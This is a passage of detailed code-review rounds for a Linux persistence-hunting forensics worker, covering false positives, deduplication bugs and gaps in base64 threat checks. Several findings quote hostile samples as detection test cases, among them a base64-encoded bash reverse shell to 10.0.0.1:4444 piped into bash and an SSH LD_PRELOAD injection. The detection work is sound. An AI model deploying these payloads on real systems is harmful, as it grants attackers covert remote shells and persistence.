   - **If we skip it:** Unprivileged user systemd units running from `/tmp` trigger false `CRITICAL` alerts and break the system-vs-user boundary distinction.

3. **Repeated SSH `environment=` options overwrite earlier values** (`workers/persistence/src/utils/linux_ssh.py:L125-135`, `L633-637`)
   - **What this is:** Parses comma-separated options from an `authorized_keys` line and flags `LD_PRELOAD` or `LD_LIBRARY_PATH` environment injections as `CRITICAL`.
   - **Problem:** OpenSSH allows multiple `environment="..."` options on one key line, but `options[k] = v` keeps only the last one. A line like `environment="LD_PRELOAD=/tmp/evil.so",environment="LANG=C" ssh-ed25519 AAAA... user@host` drops `LD_PRELOAD` and downgrades the finding from `CRITICAL` to `HIGH`.
   - **Fix:** Store repeated option keys as a list (or collect all `environment=` values) and check every value for `LD_PRELOAD` and `LD_LIBRARY_PATH`. Add a test in `tests/test_linux_ssh.py`.
   - **If we skip it:** An attacker can bypass `ENVIRONMENT_LD_PRELOAD` detection by appending any harmless `environment=` option after the malicious one.

## Should fix

4. **Systemd scanner duplicates every enabled unit on usr-merged Linux images** (`workers/persistence/src/utils/linux_systemd.py:L586-619`)
   - **What this is:** Discovers `.service` and `.timer` files across `/etc/systemd/system`, `/lib/systemd/system`, and `/usr/lib/systemd/system`.
   - **Problem:** On Ubuntu 20.04+, Debian 12+, and RHEL 9+, `/lib` is a symlink to `/usr/lib`, and `/etc/systemd/system/*.wants/*` are symlinks to `/lib/systemd/system/*`. Because `analyze_systemd` does not deduplicate by canonical target path, each enabled unit is emitted 2 to 3 times under different paths, turning ~300 vendor units into 600–900 findings with full `raw_content` in `persistence_report.json` and the Celery `task_report`.
   - **Fix:** Deduplicate discovered paths by resolved physical path (from `target.get_physical_path(path)`), keeping the first path in priority order (`/etc/systemd/system` before `/lib` and `/usr/lib`), similar to `linux_init.py:L207-212`. Add a test in `tests/test_linux_systemd.py`.
   - **If we skip it:** Real Linux disk images produce hundreds of duplicate `INFO` findings that bloat the Markdown report and the Celery result stored in Redis and PostgreSQL.

5. **Init script parser only inspects the first base64 line for nested threats** (`workers/persistence/src/utils/linux_init.py:L136-150`)
   - **What this is:** Decodes inline base64 commands in `/etc/rc.local` and SysV init scripts and checks the decoded payload for reverse shells, download cradles, and cross-boundary paths.
   - **Problem:** The nested threat checks sit inside `if dec and decoded_payload is None:`. If an init script has a benign base64 line before an encoded reverse shell, line 2's decoded command is never checked and `REVERSE_SHELL_PATTERN` is missed.
   - **Fix:** Run the threat checks whenever `dec` is not `None`, and only guard the assignment `decoded_payload = dec` with `if decoded_payload is None:`. Add a test in `tests/test_linux_init.py`.
   - **If we skip it:** A second encoded payload in `rc.local` or an `init.d` script stays at `HIGH` instead of escalating to `CRITICAL`.

## Nice to have

6. **Cron parser duplicates base64 extraction logic from `linux_heuristics.py`** (`workers/persistence/src/utils/linux_cron.py:L50-110`)
   - **What this is:** Extracts and decodes inline base64 payloads from cron commands and scripts.
   - **Problem:** It repeats the pipe, here-string, and Python `b64decode` regexes already shared in `src/utils/linux_heuristics.py`, and its only caller (`linux_cron.py:L454`) discards the first element of the returned tuple.
   - **Fix:** Call `decode_inline_base64` from `src/utils/linux_heuristics.py` and keep only the standalone high-length fallback if needed.
   - **If we skip it:** Base64 decoder updates must be applied in two places instead of one.

Verdict: fix 1, 2, 3, 4, and 5 first.
Lean: -40 lines possible.
Not checked: Live execution inside Docker against a real mounted Linux disk image via `BlockDevice`, and GitHub PR #95 discussion comments (`gh` CLI is not installed in this environment).

---

# Review Round 6

Date: 2026-12-11
Checks run:
- `uv run pytest` in `workers/persistence/` (264 passed in 1.22s)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (38 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds the `openrelik-worker-persistence` Celery worker in `workers/persistence/` to hunt Linux persistence mechanisms across mounted disk images and standalone extracted files. It implements path-safe filesystem access, OS and hostname detection, eight Linux persistence parsers, cross-boundary execution correlation, risk scoring, and JSON plus Markdown report generation, backed by 264 unit tests.

## Requirements
- R1: done
- R2: done
- R3: done
- R4: done
- R5: done (see findings 2 and 5 for parser edge cases)
- R6: done (over-matches bare temp directories; see finding 1)
- R7: done (deduplication drops distinct findings; see finding 3)
- R8: done
- R9: done (see finding 4 for report size on real disk images)
- R10: done

## Must fix

1. **Bare `/tmp` directory arguments trigger CRITICAL cross-boundary findings** (`workers/persistence/src/utils/linux_cross_boundary.py:L38-40`)
   - **What this is:** `UNQUOTED_TEMP_RE` extracts references to files inside `/tmp`, `/var/tmp`, or `/dev/shm` from system configs to flag execution from world-writable directories.
   - **Problem:** The trailing path segment `(?:/[^\s"';`]+)?` is optional, so bare directory names match. Standard Linux entries like `0 3 * * * root /usr/bin/find /tmp -type f -delete` or `chmod 1777 /tmp` in `/etc/init.d/*` are flagged as `CRITICAL` `cross_boundary_*` findings with `target_binary_path: "/tmp"`.
   - **Fix:** Require a slash and filename after the directory prefix (`r"""((?:/tmp|/var/tmp|/dev/shm)/[^\s"';`]+)"""`), matching `QUOTED_TEMP_RE` on lines 35-37, and add a test confirming bare `/tmp` arguments are ignored.
   - **If we skip it:** Standard Debian and Ubuntu disk images will flood the CRITICAL section with false positives from routine cleanup scripts and init scripts.

2. **Comments in `/etc/cron.*` scripts trigger HIGH and CRITICAL findings** (`workers/persistence/src/utils/linux_cron.py:L351-361, L402-406`)
   - **What this is:** `_parse_cron_script` analyzes periodic scripts in `/etc/cron.hourly`, `/etc/cron.daily`, `/etc/cron.weekly`, and `/etc/cron.monthly`.
   - **Problem:** It passes the full file content as `script_body` to `_build_finding`, which runs all regexes without stripping `#` comment lines. A benign script containing a comment like `# Never write backups to /home/admin/tmp` is flagged as `CRITICAL` `cross_boundary_cron`.
   - **Fix:** Filter out blank lines and `#` comment lines from `content` before passing `script_body` to `_build_finding`, matching `linux_init.py:L363-367`, while keeping the full `content` in `raw_content`.
   - **If we skip it:** Any comment mentioning `/home/`, `/tmp/`, or example shell commands in a system cron script produces false CRITICAL or HIGH alerts.

3. **Deduplication silently drops distinct findings with different payloads** (`workers/persistence/src/utils/scoring_engine.py:L250-267`)
   - **What this is:** `score_and_rank_findings` removes duplicate findings using a map keyed on `(finding.path, finding.category, _details_signature(finding.details))`.
   - **Problem:** `raw_content` is excluded from the key. When two standalone `.bashrc` files without `original_path` (which `target_resolver.py:L201-222` puts in separate targets) or two disk images in one workflow both have a backdoor on line 1 with the same flags, `details` is identical (`{"user": ..., "line_number": 1, "flags": [...]}`) and the second finding is silently dropped.
   - **Fix:** Include `finding.raw_content or ""` in the deduplication key tuple on line 253 and add a regression test with two distinct payloads on the same virtual path and line number.
   - **If we skip it:** Real persistence payloads from multi-image or multi-file workflows disappear from both the JSON and Markdown reports without warning.

## Should fix

4. **Unbounded `raw_content` in `task_report` bloats Celery results on real disk images** (`workers/persistence/src/utils/report_generator.py:L331-353`)
   - **What this is:** `format_finding_code_blocks` embeds each finding's `raw_content` into the Markdown `task_report` returned via `create_task_result` (which is base64-encoded into Redis and stored in PostgreSQL).
   - **Problem:** Assumed load is a concurrent Celery worker processing a full Linux disk image. With default settings (`min_risk_level=None`, `include_raw_content=True`), a standard Ubuntu image produces 300 to 500 `INFO` systemd unit findings plus cron scripts, each carrying up to 1 MiB of `raw_content`, easily turning `task_report` into megabytes of Redis and database payload.
   - **Fix:** Truncate `raw` in `format_finding_code_blocks` to a fixed preview cap (such as 4 KiB with a truncation notice) while keeping the full `raw_content` in `persistence_report.json`.
   - **If we skip it:** Default runs against real Linux disk images can exceed broker payload limits or make the web UI sluggish when opening the report.

5. **Decoded base64 payloads in shell profiles and systemd units skip threat checks and `base64 -id` fails to decode** (`workers/persistence/src/utils/linux_shell_profiles.py:L109-113, L240-258`; `workers/persistence/src/utils/linux_systemd.py:L341-349`)
   - **What this is:** Both parsers decode inline base64 commands into `decoded_payload` and assign threat flags.
   - **Problem:** Unlike `linux_cron.py`, `linux_init.py`, and `linux_autostart.py`, neither parser checks `decoded_payload` for reverse shells or download cradles, so `echo 'YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4wLjAuMS80NDQ0IDA+JjE=' | base64 -d | bash` in `.bashrc` or a `.service` file stays `HIGH` instead of `CRITICAL`. Also, `BASE64_DECODE_CMD_RE` in `linux_shell_profiles.py` matches `base64 -id`, while `linux_heuristics.BASE64_CMD_PATTERN` does not, leaving `decoded_payload` as `None`.
   - **Fix:** Update `BASE64_CMD_PATTERN` in `linux_heuristics.py` to accept combined short flags (`-[a-zA-Z]*[dD][a-zA-Z]*`), remove the duplicate `BASE64_DECODE_CMD_RE` in `linux_shell_profiles.py`, and run `has_reverse_shell` and `has_download_cradle` on `decoded_payload` in both parsers.
   - **If we skip it:** Base64-encoded reverse shells in shell profiles and systemd units are under-scored as `HIGH`, and `base64 -id` pipelines fail to decode.

Verdict: fix 1, 2, and 3 first.
Not checked: live `BlockDevice` disk image mounting on the dev stack (unit tests mock `BlockDevice`) and PR #95 GitHub discussion (`gh` CLI is not installed).

---

# Review Round 7

Date: 2026-12-12
Checks run:
- `uv run pytest --cov=src --cov-report=term-missing` in `workers/persistence/` (292 passed in 3.25s, 98% coverage)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (39 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds the `openrelik-worker-persistence` Celery worker in `workers/persistence/` to scan Linux disk images and extracted files for persistence mechanisms across eight vectors (systemd, cron, shell profiles, SSH, SysV init, dynamic linker preload, sudoers/PAM, and XDG autostart) plus cross-boundary execution checks. It scores, deduplicates, and ranks findings into a structured `persistence_report.json` output file and an OpenRelik Markdown task report.

## Requirements
- R1: done
- R2: done
- R3: done
- R4: done
- R5: done
- R6: done (with false-positive bugs in findings 1 and 2)
- R7: done
- R8: done
- R9: done
- R10: done

## Must fix

1. **Cross-boundary scan flags `/etc/passwd` as CRITICAL execution** (`workers/persistence/src/utils/linux_cross_boundary.py:L32`, `L482-486`)
   - **What this is:** The fallback scan in `analyze_cross_boundary` checks system config files that no earlier parser handled.
   - **Problem:** Lines 482–486 sweep every entry in `target.virtual_paths` under `/etc/`, `/lib/`, or `/usr/lib/`, and `UNQUOTED_HOME_RE` allows `:` in the username group. Passing `/etc/passwd` containing `alice:x:1000:1000::/home/alice:/bin/bash` produces a `CRITICAL` `cross_boundary_config` finding with `target_binary_path="/home/alice:/bin/bash"` and `target_binary_owner="alice:"`.
   - **Fix:** Delete lines 482–486 because `target.glob(pattern)` at line 477 already searches `target.virtual_paths` against `SYSTEM_CANDIDATE_GLOBS`. Also exclude `:` from the username group in `UNQUOTED_HOME_RE` (`r"""(/home/([^/\s"';`:]+)/[^\s"';`:]+)"""`).
   - **If we skip it:** Any extracted artifact collection that includes `/etc/passwd` or similar `/etc/` metadata files raises false `CRITICAL` alerts and hides real findings.

## Should fix

2. **Systemd `WorkingDirectory` triggers false cross-boundary CRITICAL alerts** (`workers/persistence/src/utils/linux_cross_boundary.py:L293-305`, `L326-338`)
   - **What this is:** `_search_finding_for_user_home` and `_search_finding_for_temp_path` inspect fields on existing findings to detect system configs executing files in `/home/*` or `/tmp/*`.
   - **Problem:** Both functions inspect `details["working_directory"]`, even though `_extract_executable_lines` (lines 255–265) intentionally ignores `WorkingDirectory=` and only checks `Exec*` directives. A legitimate service with `WorkingDirectory=/home/deploy/app` and `ExecStart=/usr/bin/node /opt/app/server.js` gets escalated to `CRITICAL` `cross_boundary_systemd` with `target_binary_path="/home/deploy/app"`.
   - **Fix:** Remove `"working_directory"` from the key tuples in `_search_finding_for_user_home` and `_search_finding_for_temp_path`.
   - **If we skip it:** Standard application services on Linux hosts that set a user or temp working directory are misreported as `CRITICAL` privilege-boundary violations.

3. **Decoded SSH forced-command payloads are not checked for reverse shells or temp paths** (`workers/persistence/src/utils/linux_ssh.py:L631-634`)
   - **What this is:** `_scan_single_authorized_keys_file` decodes inline base64 payloads inside `command="..."` options in `authorized_keys`.
   - **Problem:** Unlike the systemd, cron, shell profile, init, and autostart parsers, `linux_ssh.py` never inspects `decoded_payload` against `REVERSE_SHELL_PATTERNS` or `SUSPICIOUS_TMP_PATTERNS`. A forced command like `command="echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4wLjAuMS80NDQ0IDA+JjE= | base64 -d | bash"` is scored `HIGH` instead of `CRITICAL`.
   - **Fix:** After decoding `decoded_payload` at line 633, check it against `REVERSE_SHELL_PATTERNS` (appending `"REVERSE_SHELL"`) and `SUSPICIOUS_TMP_PATTERNS` (appending `"FORCED_COMMAND_TMP"`).
   - **If we skip it:** Base64-obfuscated reverse shells in SSH `authorized_keys` miss the `CRITICAL` tier and can be dropped when an analyst filters with `min_risk_level=CRITICAL`.

## Nice to have

4. **Duplicate severity score map in analyzer** (`workers/persistence/src/utils/linux_analyzer.py:L41-46`, `L70-84`)
   - **What this is:** `RISK_LEVEL_ORDER` maps each `RiskLevel` to an integer 1–4 for `min_risk_level` filtering.
   - **Problem:** `src/utils/scoring_engine.py:L97-102` already defines the identical `LEVEL_SCORE` mapping.
   - **Fix:** Import `LEVEL_SCORE` from `src.utils.scoring_engine` and drop `RISK_LEVEL_ORDER`.
   - **If we skip it:** Both tables must be kept in sync if risk levels change.

Verdict: fix 1, 2, and 3 first.
Lean: -15 lines possible.
Not checked: Live Docker image build, mounting a real disk image via `BlockDevice` (tested with mocks; assumed load is concurrent Celery workers scanning full Linux disk images with hundreds of systemd units and large artifact collections), and PR #95 GitHub comments (`gh` CLI not installed).

---

# Review Round 8

Date: 2026-12-12
Checks run:
- `uv run pytest --cov=src --cov-report=term-missing` in `workers/persistence/` (294 passed in 3.48s, 98% coverage)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (39 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds the `openrelik-worker-persistence` Celery worker in `workers/persistence/` to scan Linux disk images and extracted files for persistence mechanisms across eight vectors (systemd, cron, shell profiles, SSH, SysV init, dynamic linker preload, sudoers/PAM, and XDG autostart) plus cross-boundary execution correlation. It scores, deduplicates, and ranks findings into a JSON artifact (`persistence_report.json`) and an OpenRelik Markdown task report.

## Requirements
- R1: done
- R2: done
- R3: done
- R4: done
- R5: done
- R6: done
- R7: done
- R8: done
- R9: done
- R10: done

## Must fix

1. **Comment-only `.placeholder` files in `/etc/cron.*` emit HIGH-severity findings** (`workers/persistence/src/utils/linux_cron.py:L333-368`)
   - **What this is:** `_parse_cron_script` scans files inside `/etc/cron.hourly/`, `/etc/cron.daily/`, `/etc/cron.weekly/`, and `/etc/cron.monthly/`.
   - **Problem:** It only skips files when `content.strip()` is empty, not when `active_body` (non-comment lines) is empty. Every Debian and Ubuntu image ships `/etc/cron.{hourly,daily,weekly,monthly}/.placeholder` containing only `#` comments, which triggers `HIDDEN_PATH_EXECUTION` because the filename starts with a dot and raises four `HIGH` findings on a clean disk image.
   - **Fix:** Check `if not active_body: return []` before calling `self._build_finding`, and add a regression test with a comment-only `.placeholder` file.
   - **If we skip it:** Every standard Debian or Ubuntu disk image will report four false-positive `HIGH` findings.

2. **`HIDDEN_PATH_RE` flags normal dot-prefixed arguments in `/etc/init.d/*` scripts as HIGH severity** (`workers/persistence/src/utils/linux_init.py:L60-63,L128-130`)
   - **What this is:** `HIDDEN_PATH_RE` detects execution of hidden files or directories inside SysV init scripts and `rc.local`.
   - **Problem:** Both the leading `/` and `./` are optional in the regex (`(?:/(?:[^\s\"';\`]+/)*|(?:\./)?)`), so any token starting with `.` matches. Routine init script lines like `sleep .5`, `basename $0 .sh`, or `grep -q ".service" /etc/foo` trigger `HIDDEN_PATH_EXECUTION` (`HIGH`).
   - **Fix:** Require a path prefix before the hidden segment (`(?:/(?:[^\s\"';\`]+/)*|\./)\.[a-zA-Z0-9_-]+[^\s\"';\`]*`) so only paths like `/opt/.hidden/run` or `./.implant` match, and add a regression test for `sleep .5` and `basename $0 .sh`.
   - **If we skip it:** Clean Linux `/etc/init.d/*` scripts generate false-positive `HIGH` findings during disk image triage.

## Should fix

3. **Duplicate init findings on RHEL/Fedora images where `/etc/init.d` and `/etc/rc*.d` are symlinks** (`workers/persistence/src/utils/linux_init.py:L249-255,L352-358`)
   - **What this is:** `LinuxInitParser.parse` scans both `/etc/init.d/*` and `/etc/rc.d/init.d/*` (and both `/etc/rc[0-6S].d/*` and `/etc/rc.d/rc[0-6S].d/*`).
   - **Problem:** Unlike `linux_systemd.py:L630-637`, these loops deduplicate only by virtual path, not by resolved physical path. On RHEL, Rocky, and Fedora images where `/etc/init.d -> rc.d/init.d`, a suspicious script is reported twice under two different virtual paths, and `scoring_engine.py` keeps both because their `path` values differ.
   - **Fix:** Track `seen_physical: set[str]` via `target.get_physical_path(path)` in both loops, matching `linux_systemd.py`.
   - **If we skip it:** Every suspicious init script on RHEL-family disk images appears twice in the JSON and Markdown reports.

4. **Duplicated cross-boundary finding construction in `analyze_cross_boundary`** (`workers/persistence/src/utils/linux_cross_boundary.py:L493-560`)
   - **What this is:** The fallback target scan in `analyze_cross_boundary` builds new `Finding` objects when an earlier parser did not emit one for a system config file.
   - **Problem:** Lines 493–560 repeat the same category, technique ID, `service_name`, and flag-assembly logic already implemented in `_enrich_home_finding` (L349–381) and `_enrich_temp_finding` (L383–415). Changes to cross-boundary flags or categories must be updated in both places.
   - **Fix:** Instantiate `new_finding = Finding(path=vpath, raw_content=content)`, pass it to `_enrich_home_finding` or `_enrich_temp_finding`, and set `details["exec_start"]` when it is a systemd unit.
   - **If we skip it:** The two paths can drift apart and produce inconsistent flags or details depending on whether an earlier parser ran first.

## Nice to have

5. **Regex recompiled on every shell profile line** (`workers/persistence/src/utils/linux_shell_profiles.py:L123-136`)
   - **What this is:** `is_hidden_path_execution` checks each active line of `/etc/profile*`, `/etc/bash.bashrc`, and user RC files for hidden executables.
   - **Problem:** It calls `re.compile(...)` inside the function on every line instead of reusing a compiled constant.
   - **Fix:** Hoist the compiled regex to a module-level constant alongside `TMP_EXEC_RE` and `PROMPT_COMMAND_RE`.
   - **If we skip it:** Minor unnecessary CPU work when scanning images with many users and large profile scripts.

Verdict: fix 1, 2, 3, and 4 first.
Lean: -45 lines possible.
Not checked: Docker image build, live `BlockDevice` mounting against a real Linux disk image on the dev stack, and PR #95 GitHub comments (`gh` CLI is not installed).

---

# Review Round 9

Date: 2026-12-12
Checks run:
- `uv run pytest --cov=src --cov-report=term-missing` in `workers/persistence/` (297 passed in 3.49s, 98% coverage)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (39 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds the `openrelik-worker-persistence` Celery worker in `workers/persistence/` to scan Linux disk images and extracted files for persistence mechanisms across eight vectors (systemd, cron, shell profiles, SSH, SysV init, ld.so.preload/conf, sudoers/PAM, and XDG autostart). It correlates cross-boundary execution from system configs into user or temporary directories, scores and deduplicates findings, and outputs `persistence_report.json` alongside an OpenRelik Markdown task report.

## Requirements
- R1: done
- R2: done
- R3: done
- R4: done
- R5: done
- R6: done
- R7: done (see finding 1 for a false-positive edge case in `evaluate_risk_level`)
- R8: done
- R9: done
- R10: done

## Must fix

1. **Substring match on `/tmp` escalates normal system services to CRITICAL** (`workers/persistence/src/utils/scoring_engine.py:L166-171`)
   - **What this is:** `evaluate_risk_level` checks `target_binary_path` and `exec_start` on system services and root crontabs to escalate temporary-directory execution to `CRITICAL`.
   - **Problem:** It uses plain substring membership (`tp in target_bin` / `tp in exec_start` for `"/tmp"`, `"/var/tmp"`, `"/dev/shm"`). A standard Linux service such as `ExecStart=/usr/sbin/tmpwatch 240 /var/cache/man` or `ExecStart=/usr/bin/systemd-tmpfiles /usr/lib/tmpfiles.d/app.conf` contains the substring `"/tmp"` and gets promoted from `INFO` to `CRITICAL`.
   - **Fix:** Match temp directories on path boundaries with a compiled regex, e.g. `re.search(r"(?:^|[\s\"'=])(?:/dev/shm|/tmp|/var/tmp)(?:/|$|\s)", text)`, and add a regression test in `tests/test_scoring_engine.py`.
   - **If we skip it:** Routine Linux disk images with `tmpwatch` or `tmpfiles.d` units produce false `CRITICAL` alerts in every triage report.

2. **SSH temp-path check matches all of `/run/` instead of `/run/shm/`** (`workers/persistence/src/utils/linux_ssh.py:L42-47`)
   - **What this is:** `SUSPICIOUS_TMP_PATTERNS` flags `AuthorizedKeysCommand`, `AuthorizedKeysFile`, and `authorized_keys` forced commands pointing into world-writable temporary directories as `CRITICAL`.
   - **Problem:** The fourth pattern is `re.compile(r"/run/")` instead of `re.compile(r"/run/shm/")`. On Linux, `/run/` is the root-owned runtime directory, so legitimate configs like `command="/usr/bin/git-shell --sock /run/git/sock"` or `AuthorizedKeysCommand /run/current-system/sw/bin/sss_ssh_authorizedkeys` are flagged as `FORCED_COMMAND_TMP` or `COMMAND_IN_TMP` (`CRITICAL`), unlike the other five parsers which all match `/run/shm/`.
   - **Fix:** Change `re.compile(r"/run/")` to `re.compile(r"/run/shm/")` in `SUSPICIOUS_TMP_PATTERNS` and add a test confirming `/run/git/sock` does not trigger `FORCED_COMMAND_TMP`.
   - **If we skip it:** Valid SSH configurations referencing `/run/` sockets or runtime paths trigger false `CRITICAL` alerts.

## Nice to have

3. **Stacked sudoers tags hide target paths in `_parse_sudoers_file`** (`workers/persistence/src/utils/linux_pam_sudoers.py:L173-180`)
   - **What this is:** The sudoers parser strips tag prefixes like `NOPASSWD:` from command tokens before checking whether a rule targets `/home/` or `/tmp/`.
   - **Problem:** `re.sub(r"^(?:NO)?(?:PASSWD|EXEC|SETENV|LOG_INPUT|LOG_OUTPUT|MAIL|FOLLOW):", "", tok)` only strips one tag. A valid stacked rule like `alice ALL=(root) SETENV:NOEXEC:/tmp/script.sh` leaves `NOEXEC:/tmp/script.sh`, so `_parse_sudoers_file` misses the path when called directly (the full pipeline still catches it in `linux_cross_boundary.py`).
   - **Fix:** Wrap the tag group with `+`: `r"^(?:(?:NO)?(?:PASSWD|EXEC|SETENV|LOG_INPUT|LOG_OUTPUT|MAIL|FOLLOW):)+"`.
   - **If we skip it:** Direct callers of `analyze_pam_sudoers` miss `/home/` or `/tmp/` paths preceded by two or more sudoers tags.

4. **Duplicate severity-count loops in `build_task_report`** (`workers/persistence/src/utils/report_generator.py:L692-715`)
   - **What this is:** Counts findings per risk level for the Markdown summary table.
   - **Problem:** Four nearly identical `sum(1 for f in findings if ...)` loops repeat the same `RiskLevel` normalization four times across 24 lines.
   - **Fix:** Count all four levels in one pass using `collections.Counter`.
   - **If we skip it:** Minor extra boilerplate to read and maintain.

Verdict: fix 1 and 2 first.
Lean: -16 lines possible.
Not checked: Live Docker build and real disk-image mounting with `BlockDevice` on the dev stack (assessed against expected load of single-worker concurrent disk-image and extracted-artifact scans via unit tests and `libs/worker-common` inspection); PR #95 GitHub comments (`gh` CLI unavailable).

---

# Review Round 10

Date: 2026-12-12
Checks run:
- `uv run pytest --cov=src --cov-report=term-missing` in `workers/persistence/` (300 passed in 3.51s, 98% coverage)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (39 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds the `openrelik-worker-persistence` Celery worker in `workers/persistence/` to scan Linux disk images and extracted files for persistence mechanisms across eight vectors (systemd, cron, shell profiles, SSH, SysV init, `ld.so.preload`, sudoers/PAM, and XDG autostart) plus cross-boundary execution checks. It mounts disk images read-only via `BlockDevice`, enforces mount-root containment and a 1 MiB read cap, scores and deduplicates findings, and outputs `persistence_report.json` alongside an OpenRelik Markdown task report.

## Requirements
- R1: done
- R2: done
- R3: done
- R4: done
- R5: done
- R6: done
- R7: done
- R8: done
- R9: done
- R10: done

## Should fix

1. **Empty reports get a higher UI priority than INFO reports** (`workers/persistence/src/utils/report_generator.py:L431-456`)
   - **What this is:** `get_highest_priority()` maps the highest finding risk level to an OpenRelik `Priority` integer (higher numbers mean higher urgency: `CRITICAL=80`, `HIGH=40`, `MEDIUM=20`, `LOW=10`, `INFO=5`).
   - **Problem:** When `findings` is empty, the function falls through to `return Priority.LOW` (`10`), whereas a report with `INFO` findings returns `Priority.INFO` (`5`). A clean scan with zero findings therefore sorts above a scan that flagged `INFO` artifacts.
   - **Fix:** Return `Priority.INFO` when `findings` is empty, and update the two assertions in `workers/persistence/tests/test_report_generator.py:L335` and `L466`.
   - **If we skip it:** Clean scans appear more urgent than `INFO`-only scans in the OpenRelik UI report list.

2. **Custom `AuthorizedKeysFile` with `%h` skips `/root`** (`workers/persistence/src/utils/linux_ssh.py:L575-584`)
   - **What this is:** `_resolve_custom_pattern()` expands OpenSSH `%h` (user home directory) tokens from `AuthorizedKeysFile` directives in `sshd_config` to locate non-standard key files.
   - **Problem:** It only replaces `%h` with `/home/*`, ignoring `/root`. If an attacker sets `AuthorizedKeysFile %h/.alt_keys` and drops a backdoor key at `/root/.alt_keys`, the SSH parser misses that key file.
   - **Fix:** Expand `%h` against both `/home/*` and `/root` (a two-entry loop over `("/home/*", "/root")`) and add a unit test covering `/root/.alt_keys`.
   - **If we skip it:** Root SSH backdoors stored via a custom `%h` `AuthorizedKeysFile` path go undetected.

## Nice to have

3. **Missing display names and titles for PAM and `ld.so.preload` cross-boundary findings** (`workers/persistence/src/utils/report_generator.py:L27-34,L154-166`)
   - **What this is:** `CATEGORY_DISPLAY_NAMES` and `get_finding_title()` turn internal category names into readable Markdown table labels and headings.
   - **Problem:** `linux_cross_boundary.py` emits `cross_boundary_pam` and `cross_boundary_ld_preload`, which are absent from both mappings. Those findings fall back to `"Cross Boundary Pam"` and `"Cross Boundary Ld Preload"` in the report.
   - **Fix:** Add `cross_boundary_pam` and `cross_boundary_ld_preload` entries to `CATEGORY_DISPLAY_NAMES` and `get_finding_title()`.
   - **If we skip it:** Markdown reports show awkward unhyphenated titles for cross-boundary PAM and `ld.so.preload` findings.

4. **Duplicated reverse-shell and download-cradle pattern loops** (`workers/persistence/src/utils/linux_autostart.py:L289-299,L312-322`, `workers/persistence/src/utils/linux_init.py:L116,L132,L143,L145`, `workers/persistence/src/utils/linux_ssh.py:L628,L635`)
   - **What this is:** These three parsers check commands and decoded payloads against `REVERSE_SHELL_PATTERNS` and `DOWNLOAD_CRADLE_PATTERNS`.
   - **Problem:** `src/utils/linux_heuristics.py` already provides `has_reverse_shell()` and `has_download_cradle()` (used by the systemd, cron, and shell-profile parsers), while these modules repeat manual loops over the pattern lists.
   - **Fix:** Replace the manual loops with `has_reverse_shell()` and `has_download_cradle()`.
   - **If we skip it:** Minor extra code to read and maintain when pattern-matching helpers change.

Verdict: fix 1 and 2 first.
Lean: -20 lines possible.
Not checked: PR #95 GitHub comments (`gh` CLI unavailable), Docker image build, and live mounting of a real disk image via `BlockDevice` (assumed concurrent Celery workers processing large Linux disk images and extracted file sets).

---

# Review Round 11

Date: 2026-12-12
Checks run:
- `uv run pytest --cov=src --cov-report=term-missing` in `workers/persistence/` (301 passed in 3.53s, 98% coverage)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (39 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds the `openrelik-worker-persistence` Celery worker in `workers/persistence/` to scan Linux disk images and extracted files for persistence mechanisms across eight vectors (systemd, cron, shell profiles, SSH, SysV init, dynamic linker preload, sudoers/PAM, and XDG autostart) plus cross-boundary privilege correlation. It scores and deduplicates findings, writes a structured `persistence_report.json`, and builds an OpenRelik Markdown task report. Assumed load: concurrent Celery workers analyzing full Linux forensic disk images (hundreds of stock systemd units, usrmerge symlinks, and multi-partition mounts) as well as collections of standalone extracted files.

## Requirements
- R1: done
- R2: done
- R3: done (bug in `.conf` standalone heuristic; see finding 2)
- R4: done
- R5: done
- R6: done (duplicate findings on symlinked systemd units; see finding 1)
- R7: done
- R8: done
- R9: done
- R10: done

## Must fix

1. **Symlinked systemd units produce duplicate CRITICAL findings** (`workers/persistence/src/utils/linux_cross_boundary.py:L452-484`)
   - **What this is:** After the eight parsers run, `analyze_cross_boundary` enriches existing findings and then scans remaining system config files that were not already handled.
   - **Problem:** `handled_paths` only tracks virtual path strings, not resolved physical paths. When `analyze_systemd` deduplicates an enabled service symlink (`/etc/systemd/system/multi-user.target.wants/evil.service -> /etc/systemd/system/evil.service`) or a usrmerge symlink (`/lib/systemd/system/evil.service -> /usr/lib/systemd/system/evil.service`) by physical path, `analyze_cross_boundary` sees the skipped symlink path as unhandled in Step 2 and emits a second `cross_boundary_systemd` finding for the same unit. Because the two findings have different `path` values, `score_and_rank_findings` does not deduplicate them.
   - **Fix:** Track `handled_physical: set[str]` using `target.get_physical_path(norm_path)` in Step 1, and skip any candidate in Step 2 whose physical path is already in `handled_physical` (adding newly scanned physical paths as well). Add a regression test covering a `.wants/` symlink and a `/lib -> /usr/lib` symlink.
   - **If we skip it:** Every enabled systemd service pointing to `/home/` or `/tmp/` appears twice as a `CRITICAL` finding in both the JSON and Markdown reports.

2. **Standalone `.conf` files and systemd drop-ins are misrouted to `ld.so.conf.d`** (`workers/persistence/src/utils/target_resolver.py:L104-126`)
   - **What this is:** `infer_virtual_path_for_standalone_file` guesses a virtual system path for loose files that lack `original_path` metadata by checking filename and content snippets.
